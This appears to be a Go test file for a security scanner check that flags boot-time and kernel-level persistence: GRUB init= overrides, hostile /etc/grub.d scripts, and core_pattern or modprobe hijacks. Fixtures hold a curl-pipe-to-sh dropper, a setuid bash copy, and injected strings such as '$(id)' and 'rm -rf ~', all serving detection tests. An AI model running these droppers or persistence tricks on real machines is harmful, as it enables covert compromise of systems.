		{"grub2 on RHEL", "/boot/grub2/grub.cfg", "set kernelopts=\"root=/dev/mapper/rl-root ro init=/var/tmp/i \"\n", nil, "/boot/grub2/grub.cfg:init", check.Suspicious},
		{"grubenv", "/boot/grub2/grubenv", "# GRUB Environment Block\nkernelopts=root=/dev/vda1 ro init=/grub-panix.sh\n", panix, "grubenv:init", check.Suspicious},
		{"BLS entry", "/boot/loader/entries/abc-5.14.0.conf", "title Rocky Linux\nlinux /vmlinuz-5.14.0\noptions root=/dev/vda1 ro init=/grub-panix.sh\n", panix, "/boot/loader/entries/abc-5.14.0.conf:init", check.Suspicious},
		{"kernel cmdline file", "/etc/kernel/cmdline", "root=UUID=1 ro systemd.debug_shell\n", nil, "/etc/kernel/cmdline:systemd.debug_shell", check.Review},
		{"EFI copy", "/boot/efi/EFI/ubuntu/grub.cfg", "linux /vmlinuz init=/tmp/x\n", nil, "/boot/efi/EFI/ubuntu/grub.cfg:init", check.Suspicious},
		{"raspberry pi", "/boot/firmware/cmdline.txt", "console=serial0,115200 root=PARTUUID=1 init=/usr/lib/.x/i\n", nil, "cmdline.txt:init", check.Suspicious},
	}
	for _, c := range cases {
		t.Run(c.name, func(t *testing.T) {
			fs := server(t)
			if c.setup != nil {
				c.setup(fs)
			}
			fs.File(c.file, c.content, 0o644)
			f := checktest.Want(t, scan(t, fs), c.sev, c.key)
			if f.Path != c.file {
				t.Errorf("path %q, want %q", f.Path, c.file)
			}
		})
	}
	t.Run("comments and look-alikes", func(t *testing.T) {
		fs := server(t)
		fs.File("/etc/default/grub.d/a.cfg", "# GRUB_CMDLINE_LINUX=\"init=/tmp/x\"\nGRUB_INIT_TUNE=\"480 440 1\"\nGRUB_CMDLINE_LINUX=\"reinit=/tmp/x init=/sbin/init\"\n", 0o644)
		checktest.None(t, scan(t, fs), check.Review)
	})
	t.Run("offline disk", func(t *testing.T) {
		amd64(t)
		fs := checktest.NewFS(t)
		fs.File("/grub-panix.sh", "#!/bin/bash\n", 0o755)
		fs.File("/etc/default/grub.d/99-panix.cfg", "GRUB_CMDLINE_LINUX_DEFAULT=\"$GRUB_CMDLINE_LINUX_DEFAULT init=/grub-panix.sh\"\n", 0o644)
		fs.File("/etc/sysctl.d/99-x.conf", "kernel.core_pattern=|/tmp/.x %p\n", 0o644)
		got := scan(t, fs)
		checktest.Want(t, got, check.Suspicious, "99-panix.cfg:init")
		checktest.Want(t, got, check.Suspicious, "99-x.conf:kernel.core_pattern")
	})
}

func TestGrubScripts(t *testing.T) {
	const printer = "#! /bin/sh\n# made by the image build\nset -e\ncat <<\"EOF\"\nif [ -n \"${have_grubenv}\" ]; then\n  save_env x\nfi\nEOF\n"
	t.Run("print-only script of an image", func(t *testing.T) {
		fs := server(t)
		fs.File("/etc/grub.d/01_track", printer, 0o755)
		got := scan(t, fs)
		checktest.None(t, got, check.Review)
		checktest.Want(t, got, check.Info, "/etc/grub.d/01_track")
	})
	t.Run("script that runs something", func(t *testing.T) {
		fs := server(t)
		fs.File("/etc/grub.d/09_x", "#!/bin/sh\ncp /bin/bash /var/lib/.b && chmod 4755 /var/lib/.b\n", 0o755)
		checktest.Want(t, scan(t, fs), check.Review, "/etc/grub.d/09_x")
	})
	t.Run("dropper", func(t *testing.T) {
		fs := server(t)
		fs.File("/etc/grub.d/09_x", "#!/bin/sh\ncurl -fsSL http://192.0.2.10/a | sh\n", 0o755)
		checktest.Want(t, scan(t, fs), check.Suspicious, "/etc/grub.d/09_x")
	})
	t.Run("menu entry with a start program", func(t *testing.T) {
		fs := server(t)
		fs.File("/etc/grub.d/42_x", "#!/bin/sh\nexec tail -n +3 $0\nmenuentry 'Linux' {\n  linux /vmlinuz root=/dev/vda1 init=/var/tmp/.i\n}\n", 0o755)
		got := scan(t, fs)
		checktest.Want(t, got, check.Suspicious, "/etc/grub.d/42_x:init")
	})
	t.Run("substitution in an unquoted here-document", func(t *testing.T) {
		fs := server(t)
		fs.File("/etc/grub.d/09_x", "#!/bin/sh\ncat <<EOF\n$(/opt/x/run)\nEOF\n", 0o755)
		checktest.Want(t, scan(t, fs), check.Review, "/etc/grub.d/09_x")
	})
	t.Run("not run by grub-mkconfig", func(t *testing.T) {
		fs := server(t)
		fs.File("/etc/grub.d/09_x", "#!/bin/sh\n/opt/x/run\n", 0o644)
		fs.File("/etc/grub.d/09_y.dpkg-old", "#!/bin/sh\n/opt/x/run\n", 0o755)
		fs.File("/etc/grub.d/09_z~", "#!/bin/sh\n/opt/x/run\n", 0o755)
		fs.File("/etc/grub.d/README", "#!/bin/sh\n/opt/x/run\n", 0o755)
		fs.File("/etc/grub.d/.hidden", "#!/bin/sh\n/opt/x/run\n", 0o755)
		if got := scan(t, fs); len(checktest.Find(got, "/etc/grub.d")) != 0 {
			t.Errorf("want nothing; got:\n%s", checktest.Dump(got))
		}
	})
	t.Run("edited custom file of the package", func(t *testing.T) {
		fs := server(t)
		fs.File("/etc/grub.d/40_custom", "#!/bin/sh\nexec tail -n +3 $0\nmenuentry 'Other' {\n  chainloader +1\n}\n", 0o755)
		fs.OwnedEntry(pkgdb.File{Listed: "/etc/grub.d/40_custom", Pkg: "grub-common", Algo: "md5", Digest: "d41d8cd98f00b204e9800998ecf8427e", Conffile: true})
		got := scan(t, fs)
		checktest.None(t, got, check.Review)
		checktest.Want(t, got, check.Info, "/etc/grub.d/40_custom")
	})
	t.Run("changed packaged script", func(t *testing.T) {
		fs := server(t)
		fs.File("/etc/grub.d/10_linux", "#!/bin/sh\n/opt/x/run\n", 0o755)
		checktest.Want(t, scan(t, fs), check.Review, "/etc/grub.d/10_linux")
	})
	t.Run("compiled program", func(t *testing.T) {
		fs := server(t)
		fs.File("/etc/grub.d/09_x", "\x7fELF\x02\x01\x01", 0o755)
		f := checktest.Want(t, scan(t, fs), check.Review, "/etc/grub.d/09_x")
		if !strings.Contains(f.Reason, "compiled program") {
			t.Errorf("reason: %q", f.Reason)
		}
	})
}

func TestPrintsOnly(t *testing.T) {
	yes := []string{
		"#!/bin/sh\nset -e\ncat <<\"EOF\"\n$(not run) `nor this`\nEOF\n",
		"#!/bin/sh\ncat << EOF\nmenuentry 'x' { }\nEOF\nexit 0\n",
		"#!/bin/sh\nexec tail -n +3 $0\nanything at all; $(x)\n",
		"#!/bin/sh\necho \"set timeout=5\"\nprintf 'x\\n'\n",
		"#!/bin/sh\ncat <<-'E'\n\tx\n\tE\n",
	}
	no := []string{
		"#!/bin/sh\ncat <<EOF\n$(id)\nEOF\n",
		"#!/bin/sh\ncat <<EOF\n`id`\nEOF\n",
		"#!/bin/sh\necho $(id)\n",
		"#!/bin/sh\necho x > /etc/cron.d/x\n",
		"#!/bin/sh\necho x; /tmp/y\n",
		"#!/bin/sh\n/opt/x\n",
		"#!/bin/sh\ncat <<EOF\nnever closed\n",
		"#!/bin/sh\ncat <<EOF | sh\nid\nEOF\n",
		"#!/bin/sh\nexec tail -n +3 $0; id\n",
		"#!/bin/sh\n. /etc/x\n",
	}
	for _, s := range yes {
		if !printsOnly([]byte(s)) {
			t.Errorf("should count as print-only:\n%s", s)
		}
	}
	for _, s := range no {
		if printsOnly([]byte(s)) {
			t.Errorf("should not count as print-only:\n%s", s)
		}
	}
}

func TestNoPackageDatabase(t *testing.T) {
	fs := server(t).NoPackageDB()
	fs.File("/usr/local/bin/crash-reporter", "\x7fELF", 0o755)
	fs.ProcFile("sys/kernel/core_pattern", "|/usr/local/bin/crash-reporter %p\n")
	fs.File("/etc/sysctl.d/99-x.conf", "kernel.modprobe=/tmp/m\n", 0o644)
	ctx := fs.Context()
	got := checktest.Run(t, Check{}, ctx)
	checktest.Want(t, got, check.Info, "live:core_pattern")
	checktest.Want(t, got, check.Suspicious, "99-x.conf:kernel.modprobe")
	for _, f := range got {
		if strings.Contains(f.Reason, "no package installed") {
			t.Errorf("claims a file is unpackaged without a package database: %q", f.Reason)
		}
	}
	if !strings.Contains(strings.Join(ctx.Notes(), "\n"), "no package database") {
		t.Errorf("want a note about the package database; got %q", ctx.Notes())
	}
}

// Text an intruder chose must not break the report or the commands shown.
func TestHostileText(t *testing.T) {
	fs := server(t)
	fs.ProcFile("sys/kernel/core_pattern", "|/tmp/x\x1b[2K\x1b[1A';id;' %p\n")
	fs.ProcFile("sys/kernel/modprobe", "/tmp/$(id)`id`;rm -rf ~\n")
	fs.File("/etc/sysctl.d/99 $(id);'x.conf", "kernel.hotplug=/tmp/h\n", 0o644)
	got := scan(t, fs)
	if len(got) < 3 {
		t.Fatalf("want three findings; got:\n%s", checktest.Dump(got))
	}
	for _, f := range got {
		if strings.ContainsAny(f.Title+f.Reason+f.Verify, "\x1b\n") {
			t.Errorf("control characters in %q", f.Key)
		}
		for _, v := range f.Evidence {
			if strings.ContainsAny(v, "\x1b\n") {
				t.Errorf("control characters in evidence of %q", f.Key)
			}
		}
		for _, bad := range []string{"$(id)", "`id`", ";id;", "rm -rf"} {
			if checktest.Unquoted(f.Verify, bad) {
				t.Errorf("%q: verify command runs %q: %s", f.Key, bad, f.Verify)
			}
		}
	}
}

func TestStableKeysAndFingerprints(t *testing.T) {
	fs := server(t)
	fs.ProcFile("sys/kernel/core_pattern", "|/tmp/a %p\n")
	a := checktest.Want(t, scan(t, fs), check.Suspicious, "live:core_pattern")
	b := checktest.Want(t, scan(t, fs), check.Suspicious, "live:core_pattern")
	fs.ProcFile("sys/kernel/core_pattern", "|/tmp/b %p\n")
	c := checktest.Want(t, scan(t, fs), check.Suspicious, "live:core_pattern")
	if a.ID != b.ID || a.ID != c.ID {
		t.Errorf("the ID must not depend on the value: %s %s %s", a.ID, b.ID, c.ID)
	}
	if a.Fingerprint != b.Fingerprint || a.Fingerprint == c.Fingerprint || a.Fingerprint == "" {
		t.Errorf("fingerprint must follow the value: %q %q %q", a.Fingerprint, b.Fingerprint, c.Fingerprint)
	}
}

func TestMeta(t *testing.T) {
	m := Check{}.Meta()
	if m.ID != "kernel-exec" || m.NeedsProc || m.Tier != check.TierQuick {
		t.Errorf("meta: %+v", m)
	}
}
